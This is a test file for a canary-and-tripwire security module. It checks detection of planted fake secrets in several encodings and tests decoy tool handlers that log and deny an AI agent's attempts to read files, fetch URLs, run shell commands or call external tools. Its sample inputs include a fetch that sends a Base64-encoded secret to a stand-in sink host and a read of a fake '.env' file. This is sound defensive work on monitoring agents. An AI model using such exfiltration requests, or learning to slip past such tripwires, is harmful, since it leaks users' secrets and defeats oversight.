import { describe, expect, test } from "bun:test";
import {
  detectCanaryEncodings,
  detectRunCanariesInJsonValue,
  digestCanaryMarker,
  encodedCanaryVariants,
  normalizePercentEscapeCase,
} from "../src/security/canary-encoding";
import {
  CANARY_TRIPWIRE_LIMITS,
  CanaryCapabilityDenied,
  CanaryTelemetryEmissionError,
  createCanaryTripwire,
} from "../src/security/canary-tripwire";
import type {
  CanaryCapabilityV1,
  CanaryMarkerV1,
  CanarySandboxEventV1,
  CanaryTargetClassV1,
} from "../src/security/canary-protocol";

const RUN_ID = "run-2026-07-13-0001";
const NOW = "2026-07-13T04:05:06.000Z";

describe("canary encoding detection", () => {
  // The non-ASCII suffix makes the standard and URL-safe Base64 alphabets
  // observably different, while the quote keeps the JSON form distinct.
  const marker = 'clarissa-canary:"mu/+=? ÿÿ"';

  test("detects exact, URL, JSON, Base64, Base64URL, and hex forms", () => {
    const variants = encodedCanaryVariants(marker);
    const byEncoding = new Map(variants.map((variant) => [variant.encoding, variant.value]));

    for (const encoding of ["exact", "url", "json", "base64", "base64url", "hex"] as const) {
      const encoded = byEncoding.get(encoding);
      expect(encoded, `missing ${encoding} test variant`).toBeString();
      expect(detectCanaryEncodings(`prefix:${encoded}:suffix`, marker)).toContain(encoding);
    }
  });

  test("does not report unrelated material", () => {
    expect(detectCanaryEncodings("ordinary email content", marker)).toEqual([]);
  });

  test("does not relabel an unchanged URL or JSON representation", () => {
    expect(detectCanaryEncodings("plain-canary-marker", "plain-canary-marker")).toEqual(["exact"]);
  });

  test("detects independently mixed-case URL percent escapes", () => {
    const urlMarker = "canary:/?=ÿÿ";
    let flip = false;
    const mixedCase = encodeURIComponent(urlMarker).replace(
      /%([0-9A-F])([0-9A-F])/g,
      (_match, first: string, second: string) => {
        flip = !flip;
        return `%${flip ? first.toLowerCase() : first}${flip ? second : second.toLowerCase()}`;
      },
    );
    expect(mixedCase).not.toBe(encodeURIComponent(urlMarker));
    expect(normalizePercentEscapeCase(mixedCase)).toBe(encodeURIComponent(urlMarker));
    expect(detectCanaryEncodings(`https://sink.invalid/${mixedCase}`, urlMarker)).toContain("url");
  });

  test("detects selective percent encoding of otherwise URL-safe marker bytes", () => {
    const urlSafeMarker = "clarissa_decoy_run_ABC123";
    const selectivelyEncoded = urlSafeMarker.replace("decoy", "%64%65%63%6F%79");
    expect(detectCanaryEncodings(selectivelyEncoded, urlSafeMarker)).toContain("url");
  });

  test("detects padded and unpadded standard and URL-safe Base64", () => {
    const base64Marker = "ÿÿ";
    const standard = Buffer.from(base64Marker, "utf8").toString("base64");
    const standardUnpadded = standard.replace(/=+$/, "");
    const urlSafe = Buffer.from(base64Marker, "utf8").toString("base64url");
    const urlSafePadded = urlSafe.padEnd(Math.ceil(urlSafe.length / 4) * 4, "=");

    expect(standardUnpadded).not.toBe(standard);
    expect(urlSafe).not.toBe(standardUnpadded);
    expect(detectCanaryEncodings(standard, base64Marker)).toContain("base64");
    expect(detectCanaryEncodings(standardUnpadded, base64Marker)).toContain("base64");
    expect(detectCanaryEncodings(urlSafe, base64Marker)).toContain("base64url");
    expect(detectCanaryEncodings(urlSafePadded, base64Marker)).toContain("base64url");
  });

  test("detects mixed-case hexadecimal", () => {
    const hexMarker = "hex-canary-ÿ";
    const mixedHex = Buffer.from(hexMarker, "utf8")
      .toString("hex")
      .split("")
      .map((character, index) => (index % 2 ? character.toUpperCase() : character))
      .join("");
    expect(detectCanaryEncodings(mixedHex, hexMarker)).toContain("hex");
  });

  test("decodes JSON unicode escapes and double-encoded semantic strings", () => {
    const unicodeMarker = "clarissa-json-canary";
    const escaped = [...unicodeMarker]
      .map((character) => `\\u${character.charCodeAt(0).toString(16).padStart(4, "0")}`)
      .join("");
    expect(detectCanaryEncodings(escaped, unicodeMarker)).toContain("json");
    const matches = detectRunCanariesInJsonValue(
      { content: escaped.replaceAll("\\", "\\\\") },
      RUN_ID,
      [{ id: "json", value: unicodeMarker }],
    );
    expect(matches).toHaveLength(1);
    expect(matches[0]?.encodings).toContain("exact");
  });

  test("detects a marker split across adjacent JSON string leaves", () => {
    const splitMarker = "clarissa-split-json-canary";
    const matches = detectRunCanariesInJsonValue(
      { first: splitMarker.slice(0, 11), second: splitMarker.slice(11) },
      RUN_ID,
      [{ id: "split", value: splitMarker }],
    );
    expect(matches).toHaveLength(1);
    expect(matches[0]?.encodings).toContain("exact");
  });

  test("marker digests are stable, run-scoped, and do not expose the marker", () => {
    const spec = { id: "github-token", value: marker } satisfies CanaryMarkerV1;
    const first = digestCanaryMarker(RUN_ID, spec);
    expect(first).toBe(digestCanaryMarker(RUN_ID, spec));
    expect(first).not.toBe(digestCanaryMarker("another-run", spec));
    expect(first).toMatch(/^[a-f0-9]{64}$/);
    expect(first).not.toContain(marker);
  });
});

describe("deceptive capability tripwire", () => {
  const cases: ReadonlyArray<{
    name: keyof ReturnType<typeof createCanaryTripwire>["handlers"];
    capability: CanaryCapabilityV1;
    targetClass: CanaryTargetClassV1;
  }> = [
    { name: "Read", capability: "read", targetClass: "filesystem" },
    { name: "WebFetch", capability: "web_fetch", targetClass: "arbitrary_destination" },
    { name: "GitHub", capability: "github", targetClass: "github" },
    { name: "Shell", capability: "shell", targetClass: "process" },
    { name: "MCP", capability: "mcp", targetClass: "external_tool" },
  ];

  test("every fake capability synchronously emits a hashed event, then denies", () => {
    const emitted: CanarySandboxEventV1[] = [];
    const tripwire = createCanaryTripwire({ runId: RUN_ID, emit: (event) => emitted.push(event), now: () => NOW });

    for (const [index, item] of cases.entries()) {
      const rawTarget = `do-not-log-${item.capability}.example/private`;
      let caught: unknown;
      try {
        tripwire.handlers[item.name]({ target: rawTarget });
      } catch (error) {
        caught = error;
      }

      expect(caught).toBeInstanceOf(CanaryCapabilityDenied);
      expect(emitted).toHaveLength(index + 1);
      const event = emitted[index];
      expect(event).toMatchObject({
        protocolVersion: 1,
        messageType: "event",
        runId: RUN_ID,
        sequence: index + 1,
        observedAt: NOW,
        source: "fake_tool",
        kind: "capability_intent",
        severity: "trip",
        capability: item.capability,
        targetClass: item.targetClass,
      });
      expect(event?.argumentDigestSha256).toMatch(/^[a-f0-9]{64}$/);
      expect(JSON.stringify(event)).not.toContain(rawTarget);
    }
  });

  test("Bash is a shell alias and still trips", () => {
    const emitted: CanarySandboxEventV1[] = [];
    const { handlers } = createCanaryTripwire({ runId: RUN_ID, emit: (event) => emitted.push(event), now: () => NOW });
    expect(() => handlers.Bash({ command: "ignored" })).toThrow(CanaryCapabilityDenied);
    expect(emitted[0]?.capability).toBe("shell");
  });

  test("detects encoded marker propagation without putting raw data in telemetry", () => {
    const marker = { id: "env-production", value: 'canary-secret:"alpha/beta"' } satisfies CanaryMarkerV1;
    const encoded = Buffer.from(marker.value, "utf8").toString("base64");
    const events: CanarySandboxEventV1[] = [];
    const { handlers } = createCanaryTripwire({
      runId: RUN_ID,
      canaries: [marker],
      emit: (event) => events.push(event),
      now: () => NOW,
    });

    expect(() => handlers.WebFetch({ url: `https://sink.invalid/?q=${encoded}` })).toThrow(
      CanaryCapabilityDenied,
    );
    expect(events[0]?.canaryMatches).toHaveLength(1);
    expect(events[0]?.canaryMatches[0]?.markerDigestSha256).toBe(
      digestCanaryMarker(RUN_ID, marker),
    );
    expect(events[0]?.canaryMatches[0]?.encodings).toContain("base64");
    const serialized = JSON.stringify(events[0]);
    expect(serialized).not.toContain(marker.id);
    expect(serialized).not.toContain(marker.value);
    expect(serialized).not.toContain(encoded);
  });

  test("large and cyclic arguments produce bounded, explicitly truncated events", () => {
    const events: CanarySandboxEventV1[] = [];
    const { handlers } = createCanaryTripwire({ runId: RUN_ID, emit: (event) => events.push(event), now: () => NOW });
    const argumentsValue: { huge: string; self?: unknown } = { huge: "attacker-text-".repeat(100_000) };
    argumentsValue.self = argumentsValue;

    expect(() => handlers.Read(argumentsValue)).toThrow(CanaryCapabilityDenied);
    const event = events[0];
    expect(event?.argumentScanTruncated).toBe(true);
    expect(event?.observedArgumentBytes).toBeLessThanOrEqual(
      CANARY_TRIPWIRE_LIMITS.maxReportedArgumentBytes,
    );
    expect(JSON.stringify(event).length).toBeLessThan(2048);
    expect(JSON.stringify(event)).not.toContain("attacker-text");
  });

  test("fingerprints are canonical for object key order", () => {
    const events: CanarySandboxEventV1[] = [];
    const make = () => createCanaryTripwire({ runId: RUN_ID, emit: (event) => events.push(event), now: () => NOW });
    expect(() => make().handlers.GitHub({ owner: "acme", repo: "demo" })).toThrow();
    expect(() => make().handlers.GitHub({ repo: "demo", owner: "acme" })).toThrow();
    expect(events[0]?.argumentDigestSha256).toBe(events[1]?.argumentDigestSha256);
  });

  test("telemetry exceptions and async emitters fail closed with a distinct error", () => {
    const throwing = createCanaryTripwire({
      runId: RUN_ID,
      emit: () => {
        throw new Error("pipe closed");
      },
      now: () => NOW,
    });
    expect(() => throwing.handlers.Read({ path: "/fake/.env" })).toThrow(
      CanaryTelemetryEmissionError,
    );

    const asyncEmitter = createCanaryTripwire({
      runId: RUN_ID,
      emit: (async () => {}) as unknown as (event: CanarySandboxEventV1) => void,
      now: () => NOW,
    });
    expect(() => asyncEmitter.handlers.MCP({ server: "fake" })).toThrow(
      CanaryTelemetryEmissionError,
    );
  });

  test("configuration rejects unbounded or ambiguous marker metadata", () => {
    expect(() => createCanaryTripwire({ runId: "bad run id", emit: () => {} })).toThrow();
    expect(() =>
      createCanaryTripwire({
        runId: RUN_ID,
        canaries: [
          { id: "duplicate", value: "one" },
          { id: "duplicate", value: "two" },
        ],
        emit: () => {},
      }),
    ).toThrow();
  });

  test("handlers never invoke global fetch", () => {
    const originalFetch = globalThis.fetch;
    let fetchCalls = 0;
    globalThis.fetch = (() => {
      fetchCalls += 1;
      throw new Error("network must not be reached");
    }) as unknown as typeof fetch;
    try {
      const { handlers } = createCanaryTripwire({ runId: RUN_ID, emit: () => {}, now: () => NOW });
      expect(() => handlers.WebFetch({ url: "https://example.invalid" })).toThrow(
        CanaryCapabilityDenied,
      );
      expect(() => handlers.GitHub({ repo: "org/repo" })).toThrow(CanaryCapabilityDenied);
      expect(fetchCalls).toBe(0);
    } finally {
      globalThis.fetch = originalFetch;
    }
  });
});
